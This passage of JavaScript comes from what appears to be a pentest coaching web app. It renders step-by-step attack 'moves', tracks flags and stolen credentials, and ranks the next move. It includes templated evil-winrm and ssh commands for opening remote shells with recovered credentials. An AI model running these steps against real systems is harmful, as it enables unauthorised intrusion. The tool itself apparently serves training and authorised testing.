      + '<div class="ns-ex-term rp-term"' + (open ? '' : ' hidden') + '>' + body + '</div>'
      + '</div>';
  }

  function nsCanvasHtml(move, idx, facts, params) {
    if (!move) return '<div class="ns-canvas-head"><span class="ns-canvas-kick">Field Notes</span></div>'
      + '<div class="ns-canvas-empty">Pick a move on the left to see how to land it, step by step.</div>';
    if (move.resolvedContext) { facts = move.resolvedContext.facts; params = move.resolvedContext.params; }
    var activeEng = OBOL.store.active() || {};
    var canvasTargetIp = move.contextTarget || (params && params.target) || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || '';
    var filled = OBOL.command.fillAll(move, facts, fillOptsForTarget(activeEng, params, canvasTargetIp, move));
    var cmdText = (filled[idx] && filled[idx].filled) || '';
    var note = OBOL.fieldNote ? OBOL.fieldNote(move, idx) : null;
    var live = nsLiveDoctors(facts);
    var movePh = (OBOL.phases && OBOL.phases.phaseOfAction) ? OBOL.phases.phaseOfAction(move) : 'recon';
    var phCls = ' ns-ph-' + esc(movePh);
    var html = '<div class="ns-canvas-head' + phCls + '"><span class="ns-canvas-kick">Field Notes</span>'
      + '<span class="ns-canvas-sep">·</span>'
      + '<span class="ns-canvas-move" title="' + U.attr(move.title) + '">' + esc(move.title) + '</span></div>'
      + '<div class="ns-canvas-body' + phCls + '">';

    live.forEach(function (d) { html += nsDoctorBlock(d, facts); });

    // Staged command display
    if (cmdText) html += '<div class="ns-canvas-cmd' + phCls + '"><code>' + esc(cmdText) + '</code></div>';
    if (filled[idx] && filled[idx].webNote) {
      html += '<div class="ns-cmd-note" style="margin:6px 0 10px 0">' + fmtNote(filled[idx].webNote) + '</div>';
    }

    // "See It Run": toggleable Learn-style example run + expected output for this move.
    html += nsExampleBlock(move, idx, cmdText);

    var flagsExpl = (OBOL.command && OBOL.command.explainFlags) ? OBOL.command.explainFlags(cmdText) : [];
    var mistakes = (note && note.mistakes) || [];
    var lookSignals = (note && note.look) || [];
    var hasDoctor = (note && note.doctor) || (live && live.length > 0);

    var BC = OBOL.burpCopilot || null;
    var hasBurpTab = !!(BC && BC.isEligibleMove(move));
    var allowedTabs = hasBurpTab ? ['p1', 'p2', 'p3', 'p4', 'burp', 'all'] : ['p1', 'p2', 'p3', 'p4', 'all'];

    // Active tab preference (default: p1 for zero-scroll focused view, or burp via Smart Auto-Open)
    var activeTab = 'p1';
    try {
      var savedTab = sessionStorage.getItem('obol.pillar-tab');
      if (savedTab && allowedTabs.indexOf(savedTab) >= 0) {
        activeTab = savedTab;
      }
    } catch (e) {}
    if (hasBurpTab && _manualPillarMoveId !== move.id) {
      if (BC.shouldAutoOpen(move, facts, activeEng, canvasTargetIp)) {
        activeTab = 'burp';
      } else if (activeTab === 'burp') {
        activeTab = 'p1';
      }
    }

    // Segmented Pillar Tab Bar (keyboard navigable, zero-scroll)
    html += '<div class="anatomy-tabs" role="tablist" aria-label="Anatomy Pillars">'
      + '<button type="button" role="tab" class="anatomy-tab-btn' + (activeTab === 'p1' ? ' on' : '') + '" data-pillar-tab="p1" aria-selected="' + (activeTab === 'p1' ? 'true' : 'false') + '"><span class="tab-badge badge-p1">1</span> Goal</button>'
      + '<button type="button" role="tab" class="anatomy-tab-btn' + (activeTab === 'p2' ? ' on' : '') + '" data-pillar-tab="p2" aria-selected="' + (activeTab === 'p2' ? 'true' : 'false') + '"><span class="tab-badge badge-p2">2</span> Syntax' + (flagsExpl.length ? ' <span class="tab-count">' + flagsExpl.length + '</span>' : '') + '</button>'
      + '<button type="button" role="tab" class="anatomy-tab-btn' + (activeTab === 'p3' ? ' on' : '') + '" data-pillar-tab="p3" aria-selected="' + (activeTab === 'p3' ? 'true' : 'false') + '"><span class="tab-badge badge-p3">3</span> Gotchas' + (mistakes.length || hasDoctor ? ' <span class="tab-warn-dot" title="Gotchas or diagnostic tips available">!</span>' : '') + '</button>'
      + '<button type="button" role="tab" class="anatomy-tab-btn' + (activeTab === 'p4' ? ' on' : '') + '" data-pillar-tab="p4" aria-selected="' + (activeTab === 'p4' ? 'true' : 'false') + '"><span class="tab-badge badge-p4">4</span> Pivot</button>'
      + (hasBurpTab ? ('<button type="button" role="tab" class="anatomy-tab-btn anatomy-tab-burp' + (activeTab === 'burp' ? ' on' : '') + '" data-pillar-tab="burp" aria-selected="' + (activeTab === 'burp' ? 'true' : 'false') + '"><span class="tab-badge badge-burp">B</span> Burp Co-Pilot</button>') : '')
      + '<button type="button" role="tab" class="anatomy-tab-btn anatomy-tab-all' + (activeTab === 'all' ? ' on' : '') + '" data-pillar-tab="all" aria-selected="' + (activeTab === 'all' ? 'true' : 'false') + '">Show All</button>'
      + '</div>';

    // ---- PILLAR 1: THE GOAL ----
    var selCmdObj = (move.commands && move.commands[idx]) || null;
    var selCmdFacts = (selCmdObj && facts && facts.forAction) ? facts.forAction(move, selCmdObj) : facts;
    var _fillNoteText = function (s) {
      var raw = String(s || '');
      return raw.indexOf('{{') >= 0
        ? nsFillCommandNote(raw, move, selCmdObj, selCmdFacts, activeEng, params, canvasTargetIp, cmdText)
        : raw;
    };
    var cmdNoteRaw = (selCmdObj && selCmdObj.note)
      ? _fillNoteText(selCmdObj.note)
      : '';
    var goalText = _fillNoteText((note && note.what) || move.hypothesis || move.description || move.title);
    var whenText = _fillNoteText((note && note.when) || '');
    var winText = _fillNoteText((note && note.win) || '');
    var showCmdNote = cmdNoteRaw && cmdNoteRaw.trim() !== String(goalText || '').trim() && cmdNoteRaw.trim() !== String(whenText || '').trim();

    html += '<section class="anatomy-pillar pillar-goal" data-pillar-section="p1"' + (activeTab !== 'all' && activeTab !== 'p1' ? ' hidden' : '') + '>'
      + '<div class="pillar-header">'
      + '<span class="pillar-badge badge-p1">Pillar 1</span>'
      + '<h4 class="pillar-title">The Goal</h4>'
      + '</div>'
      + '<div class="pillar-content">'
      + (showCmdNote ? ('<p class="pillar-text" style="margin-bottom:8px"><strong>This Command:</strong> ' + fmtNote(cmdNoteRaw) + '</p>') : '')
      + '<p class="pillar-text"><strong>Objective:</strong> ' + esc(goalText) + '</p>'
      + (whenText ? ('<div class="pillar-subtext"><strong>When To Run:</strong> ' + esc(whenText) + '</div>') : '')
      + (winText ? ('<div class="ns-cn-win"><span class="ns-tick" aria-hidden="true">' + OBOL.ic('check') + '</span><span><strong>Expected Proof:</strong> ' + fmtNote(winText) + '</span></div>') : '')
      + '<div class="anatomy-pill-nav"><button type="button" class="anatomy-next-pill-btn" data-pillar-tab="p2">Next: 2. Syntax & Flags →</button></div>'
      + '</div></section>';

    // ---- PILLAR 2: SYNTAX & FLAG ANATOMY ----
    html += '<section class="anatomy-pillar pillar-syntax" data-pillar-section="p2"' + (activeTab !== 'all' && activeTab !== 'p2' ? ' hidden' : '') + '>'
      + '<div class="pillar-header">'
      + '<span class="pillar-badge badge-p2">Pillar 2</span>'
      + '<h4 class="pillar-title">Syntax & Flag Anatomy</h4>'
      + '</div>'
      + '<div class="pillar-content">';

    if (flagsExpl.length) {
      html += '<div class="anatomy-flags"><span class="anatomy-flags-head">Flag Deconstruction</span><div class="anatomy-flag-list">'
        + flagsExpl.map(function (f) {
            var fullVal = f.fullValue || f.value || '';
            var valHtml = f.value ? ('<code class="anatomy-flag-val" title="' + U.attr(fullVal) + '">' + esc(f.value) + '</code>') : '';
            return '<div class="anatomy-flag-row">'
              + '<div class="anatomy-flag-label"><span class="anatomy-flag-pill"><code>' + esc(f.flag) + '</code></span>' + valHtml + '</div>'
              + '<span class="anatomy-flag-desc">' + esc(f.meaning) + '</span>'
              + '</div>';
          }).join('')
        + '</div></div>';
    }

    var selCmd = (move.commands || [])[idx] || {};
    var stage = (OBOL.stagingFor && OBOL.pack.commandIsOnHost(selCmd)) ? OBOL.stagingFor(selCmd.tool) : null;
    if (stage && OBOL.renderToolStaging) html += OBOL.renderToolStaging(stage, params);

    if (note) {
      var setupSteps = '', setupCmds = [];
      var isCmdOnHost = OBOL.pack.commandIsOnHost(selCmd);
      var hasHostAccess = facts.has('access.shell') || facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.admin') || facts.has('access.system');
      if (isCmdOnHost && !hasHostAccess) {
        var connCmd = '';
        var winrmSslOnly = !!(OBOL.pack && OBOL.pack.isWinrmSslOnly && OBOL.pack.isWinrmSslOnly(facts));
        var hasWinrmConn = facts.has('port:5985') || facts.has('port:5986') || facts.has('winrm.reachable') || winrmSslOnly;
        if (hasWinrmConn && facts.has('credential.available')) {
          connCmd = nsFill({ cmd: "evil-winrm -i {{target}}" + (winrmSslOnly ? " -S" : "") + " -u '{{user}}' -p '{{password}}'" }, facts, params);
        } else if (facts.has('port:22') && facts.has('credential.available')) {
          connCmd = nsFill({ cmd: "ssh {{user}}@{{target}}" }, facts, params);
        } else if (facts.has('credential.available')) {
          connCmd = nsFill({ cmd: "evil-winrm -i {{target}}" + (winrmSslOnly ? " -S" : "") + " -u '{{user}}' -p '{{password}}'" }, facts, params);
        }
        if (connCmd) {
          setupCmds.unshift(connCmd);
          setupSteps = nsSetupStep('Connect to Host First (You are not in a shell yet)', connCmd) + setupSteps;
        }
      }
      (note.setup || []).forEach(function (s) {
        var cmd = nsFill(s.cmd || s, facts, params);
        if (cmd) setupCmds.push(cmd);
        setupSteps += nsSetupStep(s.label || '', cmd);
      });
      (note.use || []).forEach(function (refId) {
        setupSteps += nsReuseSteps(refId, facts, params);
      });
      if (setupSteps) {
        var allBtn = setupCmds.length >= 2
          ? '<button type="button" class="btn-copy ns-setup-all" data-copy="' + U.attr(setupCmds.join('\n')) + '" title="Copy all setup commands as one block">Copy All ' + setupCmds.length + ' Steps</button>'
          : '';
        html += '<p class="ns-cn-h">Set Up First' + allBtn + '</p><div class="ns-setup">' + setupSteps + '</div>';
      }
      if (note.land && note.land.length) {
        html += '<div class="anatomy-land"><span class="anatomy-subhead">Execution Steps</span><ul class="ns-cn-list">'
          + note.land.map(function (l) { return '<li>' + fmtNote(_fillNoteText(l)) + '</li>'; }).join('') + '</ul></div>';
      }
    }
    html += '<div class="anatomy-pill-nav">'
      + '<button type="button" class="anatomy-prev-pill-btn" data-pillar-tab="p1">← 1. Goal</button>'
      + '<button type="button" class="anatomy-next-pill-btn" data-pillar-tab="p3">Next: 3. Gotchas →</button>'
      + '</div>'
      + '</div></section>';

    // ---- PILLAR 3: THE GOTCHAS ----
    html += '<section class="anatomy-pillar pillar-gotchas" data-pillar-section="p3"' + (activeTab !== 'all' && activeTab !== 'p3' ? ' hidden' : '') + '>'
      + '<div class="pillar-header">'
      + '<span class="pillar-badge badge-p3">Pillar 3</span>'
      + '<h4 class="pillar-title">Gotchas & Traps</h4>'
      + '</div>'
      + '<div class="pillar-content">';

    if (mistakes.length) {
      html += '<div class="anatomy-mistakes"><span class="anatomy-subhead">Common Mistakes</span><ul class="ns-cn-list warn">'
        + mistakes.map(function (l) { return '<li>' + fmtNote(_fillNoteText(l)) + '</li>'; }).join('') + '</ul></div>';
    } else {
      html += '<p class="pillar-text-dim">Escape special bash characters like <code>$</code> and <code>!</code> with single quotes. Confirm domain controller name resolves in <code>/etc/hosts</code>.</p>';
    }

    if (lookSignals.length) {
      html += '<div class="anatomy-look"><span class="anatomy-subhead">What To Look For</span><ul class="ns-cn-list look">'
        + lookSignals.map(function (l) { return '<li>' + fmtNote(_fillNoteText(l)) + '</li>'; }).join('') + '</ul></div>';
    }

    if (note && note.doctor) html += nsDoctorBlock(note.doctor, facts);

    html += '<div class="anatomy-pill-nav">'
      + '<button type="button" class="anatomy-prev-pill-btn" data-pillar-tab="p2">← 2. Syntax</button>'
      + '<button type="button" class="anatomy-next-pill-btn" data-pillar-tab="p4">Next: 4. The Pivot →</button>'
      + '</div>'
      + '</div></section>';

    // ---- PILLAR 4: THE PIVOT ----
    html += '<section class="anatomy-pillar pillar-pivot" data-pillar-section="p4"' + (activeTab !== 'all' && activeTab !== 'p4' ? ' hidden' : '') + '>'
      + '<div class="pillar-header">'
      + '<span class="pillar-badge badge-p4">Pillar 4</span>'
      + '<h4 class="pillar-title">The Pivot (Next Move)</h4>'
      + '</div>'
      + '<div class="pillar-content">';

    var pivots = dynamicPivots(move);
    if (pivots.length) {
      html += '<ul class="pillar-pivot-list">'
        + pivots.map(function (p) { return '<li><strong>' + esc(p.trigger) + ':</strong> ' + esc(p.action) + '</li>'; }).join('')
        + '</ul>';
    }

    var yields = (move.produces || []).map(function (k) { return OBOL.pack.chipLabel ? OBOL.pack.chipLabel(k) : k; });
    if (yields.length) {
      html += '<div class="pillar-yields"><span>Yields Proven Facts:</span> '
        + yields.map(function (y) { return '<span class="ns-factchip">' + esc(y) + '</span>'; }).join(' ')
        + '</div>';
    }

    html += nsGtfobins(move, facts);
    html += nsOnceYouAreIn(move, facts, params);
    html += nsWorkbench(move);
    html += nsLearnMore(move);

    html += '<div class="anatomy-pill-nav">'
      + '<button type="button" class="anatomy-prev-pill-btn" data-pillar-tab="p3">← 3. Gotchas</button>'
      + '<button type="button" class="anatomy-next-pill-btn" data-pillar-tab="all">Show All 4 Pillars ≡</button>'
      + '</div>'
      + '</div></section>';

    if (hasBurpTab) {
      html += '<section class="anatomy-pillar pillar-burp" data-pillar-section="burp"' + (activeTab !== 'all' && activeTab !== 'burp' ? ' hidden' : '') + '>'
        + '<div class="pillar-header">'
        + '<span class="pillar-badge badge-burp">Burp Co-Pilot</span>'
        + '<h4 class="pillar-title">Interactive Repeater Instrument</h4>'
        + '</div>'
        + '<div class="pillar-content">'
        + BC.renderPanel({ targetIp: canvasTargetIp, move: move, facts: facts })
        + '</div></section>';
    }

    html += '</div>';
    return html;
  }

  // The aspirational "Opens Up Next" strip: capability-unlocks only, nearest first, each with its fact
  // chips. Capped to a peek with a "+N more" expander so it invites rather than overwhelms.
  var _deferredOpensMoreHtml = '';
  function nsOpensStrip(opens) {
    _deferredOpensMoreHtml = '';
    if (!opens.length) return '';
    var CAP = 8;
    function card(o) {
      var famClass = ' ns-ph-' + OBOL.phases.phaseOfAction(o.action);
      var chips = o.needs.slice(0, 3).map(function (k) { var lbl = OBOL.pack.chipLabel(k); return '<span class="ns-factchip" title="' + U.attr(lbl) + '">' + esc(lbl) + '</span>'; }).join('');
      return '<div class="ns-ocard' + famClass + '">' + OBOL.ic('lock')
        + '<div class="ns-ocard-t">' + esc(o.action.title) + '</div>'
        + '<div class="ns-needs"><span class="ns-needs-l">Needs</span>' + chips + '</div>'
        + '<div class="ns-ocard-near">' + o.steps + ' Step' + (o.steps === 1 ? '' : 's') + ' Away</div></div>';
    }
    var peek = opens.slice(0, CAP), more = opens.slice(CAP);
    if (more.length) {
      _deferredOpensMoreHtml = more.map(card).join('');
    }
    return '<section class="ns-opens"><div class="ns-opens-head">'
      + '<span class="ns-opens-kick">Opens Up Next</span>'
      + '<span class="ns-opens-sub">What a little more progress unlocks, closest first.</span>'
      + '<span class="ns-opens-n">' + opens.length + '</span></div>'
      + '<div class="ns-opens-peek">' + peek.map(card).join('') + '</div>'
      + (more.length ? '<details class="ns-opens-more"><summary>' + more.length + ' more, further out</summary>'
          + '<div class="ns-opens-peek" data-opens-deferred="1"></div></details>' : '')
      + '</section>';
  }

  // The live context rail (wide screens): access level, next move, flags, creds, recent evidence.
  // Shared with the per-target page via OBOL.rail.html.
  function railCard(title, inner) { return '<div class="rail-card"><div class="rail-h">' + esc(title) + '</div>' + inner + '</div>'; }
  function buildRail(eng, facts, topMove, targetIp) {
    var access = facts.has('access.system') ? ['SYSTEM', 'sys'] : (facts.has('access.admin') || facts.has('access.root') || facts.has('access.admin_shell')) ? ['Admin / root', 'adm']
      : (facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('foothold.webshell') || facts.has('access.desktop')) ? ['Foothold', 'fh']
      : (facts.has('credential.available') || facts.has('smb.authenticated') || facts.has('ssh.authenticated') || facts.has('rdp.authenticated') || facts.has('mssql.authenticated') || facts.has('mysql.authenticated') || facts.has('postgres.authenticated') || facts.has('ftp.authenticated')) ? ['Credentialed', 'cred'] : ['Recon', 'recon'];
    var objFacts = (facts.facts || []).filter(function (f) { return String(f.kind).indexOf('objective.') === 0 && f.state !== 'refuted'; });
    var flags = objFacts.filter(function (f) { return f.kind !== 'objective.flag_located'; });
    // Located-but-not-captured: found remotely (nxc/smb), still to be read from an on-host shell for the
    // report. Hide any whose value we have already captured on-host.
    var capturedVals = {}, capturedSlots = {};
    flags.forEach(function (f) { var v = f.value || {}; if (v.flag) capturedVals[v.flag] = 1; if (v.slot) capturedSlots[v.slot] = 1; });
    var locSeen = {};
    var located = objFacts.filter(function (f) {
      if (f.kind !== 'objective.flag_located') return false;
      var v = f.value || {};
      if ((v.flag && capturedVals[v.flag]) || (v.slot && capturedSlots[v.slot])) return false; // already captured on-host
      var key = v.path || v.flag || v.slot || ''; if (locSeen[key]) return false; locSeen[key] = 1; return true;
    });
    // Use the same deduped gather as the left switcher, so one recovered credential proven on two scopes
    // (e.g. host:10.x and host:10.y) shows ONCE here, not twice.
    var creds = [];
    try { creds = (OBOL.creds && OBOL.creds.gather) ? OBOL.creds.gather(eng, facts) : (facts.values('credential.available') || []); } catch (e) { creds = []; }
    var railTarget = targetIp || '';
    if (!railTarget && eng && (eng.targets || []).length > 1) {
      var hostScopes = {};
      (facts.facts || []).forEach(function (f) {
        if (f && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target') hostScopes[f.scope.slice(5)] = 1;
      });
      var hsKeys = Object.keys(hostScopes);
      if (hsKeys.length === 1) railTarget = hsKeys[0];
    }
    var acts = ((eng && eng.activities) || []).filter(function (a) {
      if (!railTarget) return true;
      return a && (a.target === railTarget || a.scope === 'host:' + railTarget);
    }).slice(0, 4);
    var flagsOn = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
    var flagsCardHtml = '';
    if (flagsOn || flags.length || located.length) {
      flagsCardHtml = railCard('Flags (' + flags.length + ')', (flags.length || located.length)
        ? '<ul class="rail-list rail-flags">' + flags.map(function (f) {
            var v = f.value || {}; var SL = { root: 'Root Flag', local: 'Local Flag', user: 'Local Flag' };
            var label = SL[v.slot] || U.titleCase(f.kind.split('.').pop().replace('_', ' '));
            var val = v.flag || '';
            // Show the WHOLE flag (wrapped, selectable, click-to-copy) - a captured flag is the deliverable.
            return '<li class="rail-flag"><div class="rail-flag-h"><span>' + OBOL.ic('flag') + ' ' + esc(label) + '</span>'
              + (v.name ? '<span class="rail-flag-file" title="' + U.attr(v.path || v.name) + '">' + esc(v.name) + '</span>' : '') + '</div>'
              + (val ? '<code class="rail-flag-val" data-copy="' + U.attr(val) + '" title="Click to copy">' + esc(val) + '</code>' : '') + '</li>';
          }).join('')
          + located.map(function (f) {
            var v = f.value || {}; var SL = { root: 'Root Flag', local: 'Local Flag', user: 'Local Flag' };
            var label = SL[v.slot] || 'Flag';
            return '<li class="rail-located" title="' + U.attr('located remotely at ' + (v.path || v.name || '') + ', read it from an on-host shell for the report') + '"><span>' + OBOL.ic('pin') + ' ' + esc(label) + ' <em>Located</em></span><span class="rail-produced">Capture On-Host</span></li>';
          }).join('')
          + '</ul>' + (located.length ? '<div class="rail-note">' + OBOL.ic('pin') + ' located remotely, read on the host (interactive shell) so it counts for the report.</div>' : '')
        : '<div class="rail-empty">None captured yet.</div>');
    } else {
      var hasFoothold = facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('foothold.webshell');
      var hasAdmin = facts.has('access.admin') || facts.has('access.system') || facts.has('access.root');
      var hasDomain = facts.has('loot.ntds') || facts.has('ad.domain_admin') || facts.has('ad.domain_control');
      flagsCardHtml = railCard('Objectives', '<ul class="rail-list">'
        + '<li><span>' + (hasFoothold ? OBOL.ic('check') : OBOL.ic('crosshair')) + ' Initial Foothold</span><span class="rail-produced">' + (hasFoothold ? 'Done' : 'Pending') + '</span></li>'
        + '<li><span>' + (hasAdmin ? OBOL.ic('check') : OBOL.ic('crosshair')) + ' Admin / Root</span><span class="rail-produced">' + (hasAdmin ? 'Done' : 'Pending') + '</span></li>'
        + (facts.has('ad.dc_candidate') || hasDomain ? ('<li><span>' + (hasDomain ? OBOL.ic('check') : OBOL.ic('crosshair')) + ' Domain Compromise</span><span class="rail-produced">' + (hasDomain ? 'Done' : 'Pending') + '</span></li>') : '')
        + '</ul>');
    }
    return '<aside class="context-rail" aria-label="Live context">'
      + railCard('Access', '<div class="rail-access ra-' + access[1] + '">' + esc(access[0]) + '</div>')
      + railCard('Next Move', topMove ? ('<div class="rail-move">' + esc(topMove.title) + '</div>') : '<div class="rail-empty">Log evidence to unlock moves.</div>')
      + flagsCardHtml
      + railCard('Credentials (' + creds.length + ')', creds.length
        ? '<ul class="rail-list">' + creds.slice(0, 6).map(function (c) {
            var secret = c.secret || c.password || c.nthash || c.hash || '';
            var redact = !!((eng || {}).ui || {}).reportRedact;
            var shown = !secret ? '' : (redact ? '••••••••' : (secret.length > 22 ? secret.slice(0, 22) + '…' : secret));
            return '<li><span>' + esc(c.user || c.username || 'user') + (c.domain ? '@' + esc(c.domain) : '') + '</span>'
              + (shown ? '<span class="rail-secret"' + (redact ? '' : ' title="' + U.attr(secret) + '"') + '>' + esc(shown) + '</span>' : '') + '</li>';
          }).join('') + '</ul>'
        : '<div class="rail-empty">None validated yet.</div>')
      + railCard('Recent Evidence', (acts.length
        ? '<ul class="rail-list rail-acts">' + acts.map(function (a) { var c = a.command || (a.file ? a.file : 'pasted output'); return '<li title="' + U.attr(c) + '"><code>' + esc(c.length > 30 ? c.slice(0, 30) + '…' : c) + '</code><span class="rail-produced">' + ((a.produced || []).length) + '</span></li>'; }).join('') + '</ul>'
        : '<div class="rail-empty">Paste tool output on Evidence.</div>')
        + '<a class="rail-link" href="#/history">View Full Run Log →</a>')
      + '</aside>';
  }
  OBOL.rail = { html: buildRail };

  // Shared coach computation - the SINGLE source of truth for "what's next". Used by this coach AND by
  // the engagement Hub's "Your Next Move" anchor, the Hub's per-target cards, and the Evidence summary,
  // so every screen shows the same move instead of disagreeing (the Hub used to call the old v1 ranker
  // while the coach called v2). Report-only writeup checks (OBOL.pack.isReportOnly) are pulled out of the
  // live ready/coming-up lists into their own group, so an info-severity finding (SPF/DMARC, headers, …)
  // can never headline a box you're actively working.
  var _lastCoachMemo = null;
  function computeCoach(overrideTarget) {
    var eng = OBOL.store.active();
    var targetIp = (overrideTarget !== undefined) ? overrideTarget : (OBOL.store.activeTarget ? OBOL.store.activeTarget() : null);
    var curCoachKey = '';
    if (eng && Array.isArray(eng.facts) && Array.isArray(eng.activities)) {
      var refutedSig = 0;
      for (var rfi = 0; rfi < eng.facts.length; rfi++) {
        if (eng.facts[rfi] && eng.facts[rfi].state === 'refuted') refutedSig ^= (1 << (rfi % 30));
      }
      curCoachKey = [
        eng.id || '',
        targetIp || '',
        eng.activeTarget || '',
        eng.facts.length,
        refutedSig,
        eng.facts.length ? ((eng.facts[eng.facts.length - 1] && (eng.facts[eng.facts.length - 1].id || eng.facts[eng.facts.length - 1].kind)) || '') : '',
        eng.activities.length,
        eng.activities.length ? ((eng.activities[0] && (eng.activities[0].at || eng.activities[0].action_id || eng.activities[0].actionId)) || '') : '',
        eng.ports ? JSON.stringify(eng.ports) : '',
        JSON.stringify(eng.params || {}),
        JSON.stringify(eng.contextSelections || {}),
        (eng.ui && eng.ui.lens) || '',
        (eng.ui && eng.ui.selectedWebOriginByTarget) ? JSON.stringify(eng.ui.selectedWebOriginByTarget) : '',
        eng.profile ? JSON.stringify(eng.profile) : '',
        eng.workspace ? JSON.stringify(eng.workspace) : '',
        (eng.credentials || []).length,
        (eng.bloodhound && eng.bloodhound.ingested_at) || '',
        (OBOL.context && OBOL.context.pin) ? String(OBOL.context.pin(eng)) : '',
        (OBOL.pack && OBOL.pack.ranker) || '',
        nsSel ? (String(nsSel.id || '') + ':' + String(nsSel.target || '') + ':' + String(nsSel.cmdIndex || '')) : '',
        (eng.targets || []).map(function (t) { return (t && (t.ip || t.id || '')) + ':' + ((t && t.hostname) || ''); }).join(',')
      ].join('\x01');
      if (_lastCoachMemo && _lastCoachMemo.eng === eng && _lastCoachMemo.key === curCoachKey) {
        return _lastCoachMemo.res;
      }
    }
    var computedRes = _computeCoachImpl(eng, targetIp, overrideTarget);
    if (eng && curCoachKey) _lastCoachMemo = { eng: eng, key: curCoachKey, res: computedRes };
    return computedRes;
  }
  function _hasConfirmedAclLead(facts) {
    return !!(facts && facts.has && (
      facts.has('ad.acl_lead') || facts.has('ad.control_paths')
      || facts.has('ad.attack_paths') || facts.has('ad.group_joined')
    ));
  }
  function _hasActionableUnprobedMssql(eng, ip, tfOpt) {
    if (!eng || !ip) return false;
    var tf = tfOpt || ((OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null);
    if (!tf || !tf.has) return false;
    if (tf.has('access.admin') || tf.has('access.system') || tf.has('access.root')
      || tf.has('foothold.windows') || tf.has('foothold.linux') || tf.has('access.shell')
      || tf.has('mssql.sysadmin') || tf.has('db.admin')) return false;
    var hasDbAuth = tf.has('mssql.authenticated') || (tf.has('db.session') && (tf.has('mssql.reachable') || tf.has('port:1433')
      || (typeof tf.values === 'function' && (tf.values('db.session') || []).some(function (v) { return v && /mssql/i.test(String(v.service || v.engine || v.tool || '')); }))));
    if (!hasDbAuth) return false;
    if (tf.has('mssql.linked_servers') || tf.has('db.linked_server')) return true;
    var activeSqlUser = '';
    if (OBOL.context && typeof OBOL.context.resolve === 'function') {
      try {
        var ctxMssql = OBOL.context.resolve({ engagement: eng, target: ip, facts: tf, locus: 'overview' });
        if (ctxMssql && ctxMssql.principal) activeSqlUser = _normBareUser(ctxMssql.principal);
      } catch (_e) {}
    }
    if (!activeSqlUser && typeof tf.values === 'function') {
      var authVals = (tf.values('mssql.authenticated') || []).concat(tf.values('db.session') || []);
      for (var ai = authVals.length - 1; ai >= 0; ai--) {
        var av = authVals[ai];
        if (av && (av.user || av.username || av.principal)) {
          activeSqlUser = _normBareUser(av.user || av.username || av.principal);
          if (activeSqlUser) break;
        }
      }
    }
    var acts = Array.isArray(eng.activities) ? eng.activities : [];
    var privTested = false, linkTested = false;
    for (var i = 0; i < acts.length; i++) {
      var a = acts[i];
      if (!a) continue;
      var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
      if (aTgt && aTgt !== ip) continue;
      var ok = a.outcome && a.outcome.kind;
      if (ok === 'environment-error' || ok === 'parser-error') continue;
      var cmd = String(a.command || a.dispatch || '');
      var aUser = _normBareUser((a.context && a.context.principal) || '');
      if (!aUser) {
        var uFlagM = /(?:^|\s)-u\s+(?:'([^']*)'|"([^"]*)"|([^\s;|&]+))/i.exec(cmd);
        if (uFlagM) aUser = _normBareUser(uFlagM[1] || uFlagM[2] || uFlagM[3] || '');
      }
      if (activeSqlUser && aUser && aUser !== activeSqlUser) continue;
      if (/-(?:M|-module)\s+mssql_priv\b/i.test(cmd)) privTested = true;
      if (/sys\.servers|\bis_linked\b|-(?:M|-module)\s+enum_links\b/i.test(cmd)
        || ((a.action_id || a.actionId) === 'mssql-linked-server' && a.outcome && (a.outcome.retireMove || ok === 'completed-negative'))) {
        linkTested = true;
      }
    }
    return !privTested || !linkTested;
  }
  function _hasUnrunPostProofSweep(eng, ip, tfOpt) {
    if (!eng || !ip) return false;
    var tf = tfOpt || ((OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null);
    if (!tf || !tf.has) return false;
    var isOwnedAdmin = !!(tf.has('access.admin') || tf.has('access.system') || tf.has('access.root'));
    var isRootCaptured = !!(tf.has('objective.root_flag') || tf.has('host.system_flag_sweep_complete') || tf.has('host.root_flag_sweep_complete') || tf.has('proof.captured'));
    if (!isOwnedAdmin || !isRootCaptured) return false;
    if (tf.has('ad.dc_candidate') || tf.has('ad.domain_controller')) return false;
    if (!(tf.has('host.multihomed') || tf.has('ad.domain_known') || tf.has('host.domain'))) return false;
    if (!(tf.has('smb.authenticated') || tf.has('winrm.authenticated') || tf.has('ssh.authenticated') || tf.has('foothold.windows') || tf.has('foothold.linux') || tf.has('access.shell'))) return false;
    var hasRemainingAdOrPivot = Array.isArray(eng.targets) && eng.targets.some(function (ot) {
      var otIp = String((ot && (ot.ip || ot.id)) || '').trim();
      if (!otIp || otIp === ip) return false;
      var otf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(otIp) : null;
      if (!otf || !otf.has) return false;
      if (otf.has('access.admin') || otf.has('access.system') || otf.has('access.root') || otf.has('objective.root_flag')) return false;
      return !!(ot.domain || otf.has('ad.dc_candidate') || otf.has('ad.domain_controller') || otf.has('ad.domain_known') || otf.has('host.domain') || otf.has('kerberos.reachable') || otf.has('tunnel.reachable_via_pivot') || _isUnreachedPivotHost(eng, otIp));
    });
    if (!hasRemainingAdOrPivot) return false;
    var ranked = rankFor(tf, { target: ip, engagement: eng });
    return !!(ranked && Array.isArray(ranked.onFlow) && ranked.onFlow.some(function (m) { return m && m.id === 'post-proof-loot-sweep'; }));
  }
  function _computeCoachImpl(eng, targetIp, overrideTarget) {
    if (!targetIp && OBOL.context && (eng.targets || []).length > 1) {
      var computations = eng.targets.filter(function (t) { return t.ip || t.id; }).map(function (t) {
        return rankFor(OBOL.store.factSetForTarget(t.ip || t.id), {target:t.ip || t.id});
      });
      if (computations.length) {
        var hasAnyOpenHost = eng.targets.some(function (t) {
          var tip = t && (t.ip || t.id);
          return tip && _hostOpenPorts(eng, tip).length > 0;
        });
        var flagsOnAll = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
        var hostCompMap = {};
        var hostAccessTierMap = {};
        var anyIncompleteHost = false;
        computations.forEach(function (c) {
